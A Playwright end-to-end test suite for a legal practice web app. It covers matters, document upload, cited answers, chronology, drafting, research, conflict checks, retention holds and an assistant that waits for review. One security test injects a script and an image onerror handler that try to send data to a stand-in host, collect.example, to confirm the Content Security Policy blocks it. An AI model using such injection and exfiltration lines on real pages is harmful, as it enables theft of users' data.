import { expect, test, type Page } from "@playwright/test";
import { API, PLATFORM_ADMIN, grantPlatformAdmin } from "./env";
import { pdf } from "./pdf";

const PASSWORD = "browser-test-pass-1";
let n = 0;

async function register(page: Page, firm = "Rao Chambers", email = `owner${Date.now()}${n++}@rao-chambers.in`) {
  await page.goto("/login");
  await page.getByRole("button", { name: "New chambers? Create a workspace" }).click();
  const inputs = page.locator("form input");
  await inputs.nth(0).fill(firm);
  await inputs.nth(1).fill("Asha Rao");
  await page.locator('input[type="email"]').fill(email);
  await page.locator('input[type="password"]').fill(PASSWORD);
  await page.getByRole("button", { name: "Create workspace" }).click();
  await expect(page.getByRole("heading", { name: "Matters" })).toBeVisible();
  return email;
}

async function newMatter(page: Page, title: string) {
  await page.getByRole("button", { name: "New matter" }).click();
  await page.getByPlaceholder("e.g. Acme Traders v. Zenith Supplies").fill(title);
  await page.getByRole("button", { name: "Create matter" }).click();
  await page.getByRole("link", { name: title }).click();
  await expect(page.getByRole("heading", { name: title })).toBeVisible();
}

const tab = (page: Page, name: string) => page.locator(".tabs").getByRole("button", { name, exact: true }).click();

test.beforeEach(({ page }) => {
  page.on("console", (m) => {
    if (/Content Security Policy/i.test(m.text())) throw new Error(m.text());
  });
  page.on("pageerror", (e) => {
    throw e;
  });
});

test("from upload to a list of dates", async ({ page }) => {
  await register(page);
  await newMatter(page, "Acme v. Zenith");
  await tab(page, "Documents");
  await page.locator('input[type="file"]').setInputFiles({
    name: "plaint.pdf",
    mimeType: "application/pdf",
    buffer: pdf([["The plaintiff entered into a supply agreement with the defendant on 12.03.2021."], ["The goods were delivered on 2 June 2021 at the Okhla warehouse."]]),
  });
  await expect(page.getByText("ready", { exact: true })).toBeVisible({ timeout: 30_000 });

  await tab(page, "Ask");
  await page.locator("textarea").fill("When were the goods delivered at the Okhla warehouse?");
  await page.getByRole("button", { name: "Ask", exact: true }).last().click();
  await expect(page.getByText("quote found").first()).toBeVisible({ timeout: 30_000 });
  await page.getByRole("link", { name: "plaint.pdf, page 2" }).first().click();
  await expect(page.locator("mark").first()).toBeVisible();
  await page.goBack();
  await tab(page, "Ask"); // the conversation was saved
  await page.locator("#conversation").selectOption({ label: "When were the goods delivered at the Okhla warehouse?" });
  await expect(page.getByText("quote found").first()).toBeVisible();

  await tab(page, "Chronology");
  await page.getByRole("button", { name: "Extract chronology" }).click();
  await expect(page.getByText(/events suggested from 1 documents/)).toBeVisible({ timeout: 30_000 });
  const delivery = page.locator(".event", { hasText: "2 Jun 2021" });
  await delivery.getByRole("button", { name: "Approve" }).click();
  await expect(delivery.getByText("approved")).toBeVisible();

  await tab(page, "Drafting");
  await page.getByRole("button", { name: "Prepare List of Dates" }).click();
  await expect(page.getByText("draft - requires review")).toBeVisible();
  await expect(page.getByRole("cell", { name: /The goods were delivered on 2 June 2021/ })).toBeVisible();
  await expect(page.getByText("supply agreement with the defendant")).toHaveCount(0); // not approved
});

test("invite a colleague, who sees nothing until a matter is shared", async ({ page, browser }) => {
  await register(page);
  await newMatter(page, "Private matter");
  await page.goto("/admin");
  await page.locator(".tabs").getByRole("button", { name: "Team" }).click();
  await page.locator('input[type="email"]').fill(`junior${Date.now()}@rao-chambers.in`);
  await page.getByRole("button", { name: "Invite" }).click();
  const link = await page.locator(".notice .mono").innerText();

  const other = await (await browser.newContext()).newPage();
  await other.goto(link);
  await expect(other.getByRole("heading", { name: "Join Rao Chambers" })).toBeVisible();
  await other.getByLabel("Your name").fill("Vikram");
  await other.getByLabel(/Choose a password/).fill(PASSWORD);
  await other.getByRole("button", { name: "Accept invitation" }).click();
  await expect(other.getByRole("heading", { name: "Matters" })).toBeVisible();
  await expect(other.getByText("Private matter")).toHaveCount(0);
});

test("signing out ends the session on the server", async ({ page }) => {
  await register(page);
  const kept = await page.context().cookies(`${API}/api`);
  expect(kept.map((c) => [c.name, c.httpOnly, c.sameSite])).toEqual([["vidhi_session", true, "Strict"]]);
  expect(await page.evaluate(() => JSON.stringify(localStorage) + document.cookie)).not.toContain(kept[0].value);
  await page.getByRole("button", { name: "Sign out" }).click();
  await expect(page).toHaveURL(/login/);
  expect(await page.context().cookies(`${API}/api`)).toEqual([]);
  await page.context().addCookies(kept); // a copy of the cookie is worth nothing now
  await page.evaluate(() => localStorage.setItem("vidhi.signed-in", "x"));
  await page.goto("/matters");
  await expect(page).toHaveURL(/login/);
});

test("account page: authenticator set-up starts and sessions are listed", async ({ page }) => {
  await register(page);
  await page.goto("/account");
  await expect(page.getByText("this one")).toBeVisible();
  await page.getByLabel("Your password").fill(PASSWORD);
  await page.getByRole("button", { name: "Set up" }).click();
  await expect(page.getByText(/enter a setup key/)).toBeVisible();
  await page.getByLabel("Code shown by the app").fill("000000");
  await page.getByRole("button", { name: "Confirm code" }).click();
  await expect(page.getByText("That code is not right", { exact: false })).toBeVisible();
});

test("research: sections, citations and a warning about later treatment", async ({ page, request }) => {
  await register(page, "Corpus team", PLATFORM_ADMIN);
  grantPlatformAdmin(PLATFORM_ADMIN);
  const headers = { Authorization: `Bearer ${(await page.context().cookies(`${API}/api`))[0].value}` };
  const source = await (await request.post(`${API}/api/corpus/sources`, { headers, data: { name: "Invented material", terms_review_date: "2026-12-01", commercial_use: "allowed" } })).json();
  const add = async (fields: Record<string, string>, pages: string[][]) => {
    const form = new FormData();
    Object.entries({ source_id: source.id, ...fields }).forEach(([k, v]) => form.append(k, v));
    form.append("file", new Blob([new Uint8Array(pdf(pages))]), "a.pdf");
    const r = await fetch(`${API}/api/corpus/authorities`, { method: "POST", headers, body: form });
    expect(r.status).toBe(201);
  };
  await add({ authority_type: "act", title: "Sample Cheques Act", effective_date: "1999-04-01" }, [["1. Short title.- This is the Sample Cheques Act.", "138. Dishonour of cheque.- Where a cheque is returned the drawer is liable."]]);
  await add({ authority_type: "judgment", title: "Omega v. Sigma", citation: "AIR 1998 SC 456" }, [["1. The notice period for a dishonoured cheque runs from the memo."]]);
  await add({ authority_type: "judgment", title: "Alpha v. Beta", citation: "2021 INSC 900" }, [["1. The decision in AIR 1998 SC 456 stands overruled on dishonour of a cheque."]]);
  await expect.poll(async () => (await (await request.get(`${API}/api/research/coverage`, { headers })).json()).total, { timeout: 30_000 }).toBe(3);

  await page.goto("/research");
  await expect(page.getByText(/Covers 3 documents from Invented material/)).toBeVisible();
  await page.getByPlaceholder(/interest on delayed payment/).fill("section 138 dishonour of cheque");
  await page.getByRole("button", { name: "Search passages" }).click();
  await expect(page.locator(".source").first()).toContainText("s. 138");
  await expect(page.getByText(/May have been overruled by Alpha v. Beta/).first()).toBeVisible();

  await page.getByText("Check the citations in a text").click();
  await page.locator("#cite-text").fill("See 2021 INSC 900 and (2010) 9 SCC 999.");
  await page.getByRole("button", { name: "Check citations" }).click();
  await expect(page.getByText("in the corpus", { exact: true })).toBeVisible();
  await expect(page.getByText("not in this corpus - check it yourself")).toBeVisible();

  await page.goto("/admin");
  await page.locator(".tabs").getByRole("button", { name: "Legal corpus" }).click();
  await page.getByRole("button", { name: "Confirm" }).click();
  await expect(page.getByText(/to review \(/)).toHaveCount(0);
  await page.goto("/research");
  await page.getByPlaceholder(/interest on delayed payment/).fill("AIR 1998 SC 456");
  await page.getByRole("button", { name: "Search passages" }).click();
  await page.locator(".source").getByRole("link", { name: "Omega v. Sigma" }).first().click();
  await expect(page.locator(".error")).toContainText("Overruled by Alpha v. Beta");
});

test("evidence: facts, a link to a page, and statements that differ", async ({ page }) => {
  await register(page);
  await newMatter(page, "Himgiri v. Sutlej");
  await tab(page, "Documents");
  const lines = {
    "plaint.pdf": ["PLAINT", "The plaintiff most respectfully states in this plaint and petition:", "1. The second lot of yarn was delivered to the defendant on 16 August 2022."],
    "reply.pdf": ["WRITTEN STATEMENT", "This written statement and reply is filed by the defendant.", "1. The second lot of yarn was delivered to the defendant on 24 August 2022."],
  };
  for (const [name, text] of Object.entries(lines)) {
    await page.locator('input[type="file"]').setInputFiles({ name, mimeType: "application/pdf", buffer: pdf([text]) });
    await expect(page.getByRole("link", { name })).toBeVisible({ timeout: 30_000 });
  }
  await expect(page.getByText("ready", { exact: true })).toHaveCount(2, { timeout: 30_000 });

  await tab(page, "Evidence");
  await page.getByRole("button", { name: "Find facts" }).click();
  await expect(page.getByTestId("fact")).toHaveCount(2, { timeout: 30_000 });
  const first = page.getByTestId("fact").filter({ hasText: "16 August 2022" });
  await first.getByRole("button", { name: "Add evidence" }).click();
  await first.getByLabel("Document").selectOption({ label: "reply.pdf" });
  await first.getByLabel("Relation").selectOption("contradicts");
  await first.getByLabel("Quotation").fill("words that are not on the page");
  await first.getByRole("button", { name: "Save link" }).click();
  await expect(page.getByText("The quotation was not found on that page")).toBeVisible();
  await first.getByLabel("Quotation").fill("delivered to the defendant on 24 August 2022");
  await first.getByRole("button", { name: "Save link" }).click();
  await expect(first.getByRole("link", { name: "reply.pdf, page 1" })).toBeVisible();
  await first.getByRole("button", { name: "Approve" }).click();

  await page.getByLabel("plaint.pdf").check();
  await page.getByLabel("reply.pdf").check();
  await page.getByRole("button", { name: "Compare", exact: true }).click();
  await expect(page.getByTestId("finding").first()).toContainText("may be the same event", { timeout: 30_000 });

  await page.getByRole("button", { name: "Matrix as draft" }).click();
  await expect(page.getByText("Evidence matrix").first()).toBeVisible();
  await expect(page.getByText("reply.pdf").first()).toBeVisible();
});

test("drafting: write, edit, compare versions, approve with open points, print a clean copy", async ({ page }) => {
  await register(page);
  await newMatter(page, "Himgiri v. Sutlej Knits");
  await tab(page, "Evidence");
  await page.getByRole("button", { name: "Add fact" }).click();
  await page.getByLabel("Fact", { exact: true }).fill("Invoice HY/2231 for Rs. 4,00,000 fell due on 30 September 2022.");
  await page.getByRole("button", { name: "Save fact" }).click();
  await expect(page.getByTestId("fact")).toHaveCount(1);

  await tab(page, "Drafting");
  await page.getByText(/Details only you know/).click();
  await page.getByLabel("Subject").fill("Unpaid invoice");
  await page.getByRole("button", { name: "Write draft" }).click();
  await expect(page.getByRole("heading", { name: /^Legal notice - / })).toBeVisible({ timeout: 30_000 });
  await expect(page.getByText("Unpaid invoice")).toBeVisible();
  await expect(page.locator(".document")).toContainText("1. Invoice HY/2231 for Rs. 4,00,000 fell due on 30 September 2022. [S1]");
  await expect(page.getByTestId("issues")).toContainText("To fill in: Date of the notice");

  await page.getByRole("button", { name: "Edit" }).click();
  await page.getByLabel("Text").fill("# LEGAL NOTICE\n\n1. Invoice HY/2231 for Rs. 5,00,000 fell due on 30 September 2022. [S1]\n\n2. Pay within fifteen days.");
  await page.getByRole("button", { name: "Save" }).click();
  await expect(page.getByTestId("issues")).toContainText("Figure not in the quoted text: Rs. 5,00,000");
  await page.getByText("Earlier versions (1)").click();
  await page.getByRole("button", { name: "Compare with now" }).click();
  await expect(page.getByText("Version 1 compared with version 2")).toBeVisible();
  await expect(page.locator(".redline del").first()).toBeVisible();

  page.on("dialog", (d) => d.accept());
  await page.getByRole("button", { name: "Approve", exact: true }).click();
  await page.getByRole("button", { name: "Approve anyway" }).click();
  await expect(page.getByText("approved by advocate")).toBeVisible();
  await page.getByRole("button", { name: "Clean copy" }).click();
  await expect(page.locator(".document")).not.toContainText("[S1]");
  await page.emulateMedia({ media: "print" });
  await expect(page.locator(".sidebar")).toBeHidden();
  await expect(page.getByTestId("issues")).toBeHidden();
  await expect(page.locator(".document")).toContainText("Pay within fifteen days.");
  await page.emulateMedia({ media: "screen" });

  await page.goto("/templates");
  await page.getByRole("row", { name: /^Affidavit/ }).getByRole("button", { name: "Copy" }).click();
  await page.getByLabel("Text").fill("# AFFIDAVIT\n\n{{judge}}");
  await page.getByRole("button", { name: "Save template" }).click();
  await expect(page.locator(".error")).toContainText("Unknown field: {{judge}}");
  await page.getByLabel("Text").fill("# AFFIDAVIT\n\n{{facts: What the deponent saw}}");
  await page.getByRole("button", { name: "Save template" }).click();
  await expect(page.getByRole("row", { name: /^Our affidavit/ })).toBeVisible();
});

test("enquiry: read the statement, review, check conflicts, create the matter", async ({ page }) => {
  await register(page);
  page.on("dialog", (d) => d.accept());
  await page.getByRole("link", { name: "Clients" }).click();
  await page.getByRole("button", { name: "New client" }).click();
  await page.getByLabel("Name", { exact: true }).fill("Sutlej Knits Pvt. Ltd.");
  await page.getByRole("button", { name: "Save client" }).click();
  await expect(page.getByRole("button", { name: "Sutlej Knits Pvt. Ltd." })).toBeVisible();

  await page.getByRole("link", { name: "Enquiries" }).click();
  await page.getByRole("button", { name: "New enquiry" }).click();
  await page.getByLabel("Client's name").fill("Himgiri Yarns");
  await page.getByLabel(/^Other parties/).fill("Sutlej Knits - Defendant");
  await page.getByLabel("What the client said, in their words").fill("The yarn was delivered on 16 August 2022. They have not paid.");
  await page.getByRole("button", { name: "Save enquiry" }).click();
  await page.getByRole("button", { name: "Read the statement" }).click();
  const event = page.getByTestId("item").filter({ hasText: "16 August 2022" });
  await expect(event).toBeVisible({ timeout: 30_000 });
  await event.getByRole("button", { name: "Approve" }).click();
  await expect(event.getByText("approved")).toBeVisible();

  await page.getByRole("button", { name: "Check names" }).click();
  await expect(page.getByText("possible conflict", { exact: true })).toBeVisible();
  await page.getByRole("button", { name: "Approve enquiry" }).click();
  await expect(page.locator(".error")).toContainText("may act, or may have acted, for the other side");
  await page.getByLabel("Conflict note").fill("Different company; confirmed with the client.");
  await page.getByRole("button", { name: "Approve enquiry" }).click();
  await page.getByRole("button", { name: "Create matter" }).click();
  await expect(page.getByRole("heading", { name: "Himgiri Yarns v. Sutlej Knits" })).toBeVisible();

  await tab(page, "Chronology");
  await expect(page.getByText("16 Aug 2022").first()).toBeVisible();
  await tab(page, "Overview & sharing");
  await expect(page.getByLabel("Client record of Himgiri Yarns")).toHaveValue(/.+/);
  await page.getByLabel("New note").fill("Ask for the goods receipt.");
  await page.getByRole("button", { name: "Add note" }).click();
  await expect(page.getByText("Ask for the goods receipt.")).toBeVisible();
  await page.getByText("Activity in this matter").click();
  await expect(page.getByText("note - create")).toBeVisible();
  await page.getByRole("button", { name: "Save", exact: true }).click();
  await expect(page.getByText("Saved")).toBeVisible();
});

test("court: an order from a document, its directions, and an honest source status", async ({ page }) => {
  await register(page);
  await newMatter(page, "A v. B");
  await tab(page, "Documents");
  await page.locator('input[type="file"]').setInputFiles({
    name: "order.pdf", mimeType: "application/pdf",
    buffer: pdf([["IN THE SAMPLE COURT", "Coram: Hon'ble Judge", "Order dated 5 March 2030", "1. Heard counsel.", "2. The defendant shall file a reply within four weeks from today."]]),
  });
  await expect(page.getByText("ready", { exact: true })).toBeVisible({ timeout: 30_000 });
  await tab(page, "Diary");
  await expect(page.getByText("No court data source is connected.", { exact: false })).toBeVisible();
  await page.getByRole("button", { name: "Find orders in documents" }).click();
  const order = page.getByTestId("order");
  await expect(order.getByText("check the date")).toBeVisible();
  await order.getByRole("button", { name: "Date is right" }).click();
  await expect(order.getByText("check the date")).toHaveCount(0);
  await order.getByRole("button", { name: "Read directions" }).click();
  await expect(page.getByText("1 direction found.", { exact: false })).toBeVisible({ timeout: 30_000 });
  await expect(page.getByText("4 weeks from the order of 05.03.2030", { exact: false })).toBeVisible();
  await page.getByRole("button", { name: "Approve" }).click();
  await expect(page.getByRole("row", { name: /shall file a reply/ })).toContainText("2 Apr 2030");
  await page.getByRole("link", { name: "Notifications" }).click();
  await expect(page.getByText("Nothing yet.")).toBeVisible();
});

test("assistant: a plan waits for review before it writes a document", async ({ page }) => {
  await register(page);
  await newMatter(page, "Himgiri v. Sutlej");
  await tab(page, "Documents");
  await page.locator('input[type="file"]').setInputFiles({
    name: "plaint.pdf", mimeType: "application/pdf",
    buffer: pdf([["PLAINT", "The plaintiff most respectfully states in this plaint:", "1. Invoice HY/2231 for Rs. 4,00,000 fell due on 30 September 2022."]]),
  });
  await expect(page.getByText("ready", { exact: true })).toBeVisible({ timeout: 30_000 });
  await tab(page, "Assistant");
  await page.locator("#request").fill("Extract the facts and the evidence, and draft a legal notice");
  await page.getByRole("button", { name: "Propose steps" }).click();
  const steps = page.getByTestId("step");
  await expect(steps).toHaveCount(5, { timeout: 30_000 });
  await page.getByRole("button", { name: "Remove Find evidence for and against each fact" }).click();
  await expect(steps).toHaveCount(4);
  await page.getByLabel("You act for").selectOption("claimant");
  await expect(page.getByLabel("You act for")).toHaveValue("claimant");
  await page.getByRole("button", { name: "Start", exact: true }).click();
  await expect(page.getByTestId("review")).toContainText("facts: 0 approved, 1 not reviewed", { timeout: 30_000 });
  await page.getByRole("button", { name: "Continue", exact: true }).click();
  await expect(page.getByTestId("review")).toContainText("the document would be an empty structure");

  await tab(page, "Evidence");
  await page.getByRole("button", { name: "Approve" }).first().click();
  await expect(page.getByText("approved").first()).toBeVisible();
  await page.getByRole("link", { name: "Notifications" }).click();
  await page.getByRole("link", { name: "Himgiri v. Sutlej" }).click();
  await page.getByRole("button", { name: /^Extract the facts/ }).click();
  await expect(page.getByTestId("review")).toContainText("facts: 1 approved, 0 not reviewed");
  await page.getByRole("button", { name: "Continue", exact: true }).click();
  await expect(page.getByTestId("plan").getByText("finished")).toBeVisible({ timeout: 30_000 });
  await page.getByRole("link", { name: "Open the draft" }).click();
  await expect(page.locator(".document")).toContainText("Invoice HY/2231");
  await page.getByRole("button", { name: "Ask for a second reading" }).click();
  await expect(page.getByText("there was no second reading", { exact: false })).toBeVisible({ timeout: 30_000 });
});

test("the page runs only its own scripts, and still opens an original file", async ({ page, context }) => {
  const r = await page.goto("/login");
  expect(r!.headers()["content-security-policy"]).toMatch(/script-src 'self' 'nonce-[^']+';/);
  const probe = await context.newPage(); // without the check above for blocked content
  await probe.goto("/login");
  const ran = await probe.evaluate(async () => {
    const s = document.createElement("script");
    s.textContent = "window.injected = true";
    document.body.append(s);
    const img = document.createElement("img");
    img.setAttribute("onerror", "window.injected = true");
    img.src = "https://collect.example/?q=secret";
    document.body.append(img);
    const sent = await fetch("https://collect.example/").then(() => true, () => false);
    await new Promise((f) => setTimeout(f, 300));
    return [(window as unknown as { injected?: boolean }).injected ?? false, sent];
  });
  expect(ran).toEqual([false, false]);

  await register(page);
  await newMatter(page, "Original");
  await tab(page, "Documents");
  await page.locator('input[type="file"]').setInputFiles({ name: "order.pdf", mimeType: "application/pdf", buffer: pdf([["THE ORIGINAL ORDER"]]) });
  await expect(page.getByText("ready", { exact: true })).toBeVisible({ timeout: 30_000 });
  const popup = context.waitForEvent("page");
  await page.getByRole("button", { name: "Original", exact: true }).click();
  const opened = await popup;
  await expect.poll(() => opened.evaluate(() => document.contentType)).toBe("application/pdf"); // the new tab starts empty
});

test("a matter on hold cannot be deleted, and the firm chooses how long to keep things", async ({ page }) => {
  page.on("dialog", (d) => d.accept());
  await register(page);
  await newMatter(page, "Appeal pending");
  const matter = page.url();
  await page.goto("/admin");
  await page.getByRole("button", { name: "Retention", exact: true }).click();
  await page.getByLabel("Clear questions and AI answers", { exact: false }).fill("365");
  await page.getByRole("button", { name: "Save", exact: true }).click();
  await expect(page.getByText("Saved", { exact: true })).toBeVisible();
  await page.getByLabel("Clear questions and AI answers", { exact: false }).fill("7");
  await page.getByRole("button", { name: "Save", exact: true }).click();
  await expect(page.locator(".error")).toContainText("30");
  await page.getByLabel("Matter", { exact: true }).selectOption({ label: "Appeal pending" });
  await page.getByLabel("Reason").fill("Second appeal in the High Court");
  await page.getByRole("button", { name: "Put on hold" }).click();
  await expect(page.getByTestId("holds")).toContainText("Second appeal in the High Court");

  await page.goto(matter);
  await tab(page, "Overview & sharing");
  await expect(page.getByText("On hold: Second appeal in the High Court", { exact: false })).toBeVisible();
  await expect(page.getByRole("button", { name: "Delete permanently" })).toBeDisabled();

  await page.goto("/admin");
  await page.getByRole("button", { name: "Quality", exact: true }).click();
  await expect(page.getByTestId("suggestions")).toContainText("evidence links");
  await page.getByRole("button", { name: "Retention", exact: true }).click();
  await page.getByRole("button", { name: "Release" }).click();
  await expect(page.getByText("Released", { exact: true })).toBeVisible();
});

test("navigation: the open page is marked, a reload keeps the tab, and a phone gets a menu", async ({ page }) => {
  await register(page);
  await newMatter(page, "Himgiri v. Sutlej");
  await expect(page.locator(".sidebar [aria-current]")).toHaveText("Matters");
  await tab(page, "Diary");
  await page.reload();
  await expect(page.locator(".tabs [aria-current]")).toHaveText("Diary");

  await page.setViewportSize({ width: 390, height: 780 });
  const clients = page.getByRole("link", { name: "Clients" });
  await expect(clients).toBeHidden();
  await page.getByRole("button", { name: "Menu" }).click();
  await clients.click();
  await expect(page.getByRole("heading", { name: "Clients", exact: true })).toBeVisible();
  await expect(clients).toBeHidden(); // the menu closed
  expect(await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)).toBeLessThanOrEqual(0);

  await page.goto("/no-such-page");
  await expect(page.getByText("There is no page at this address")).toBeVisible();
});
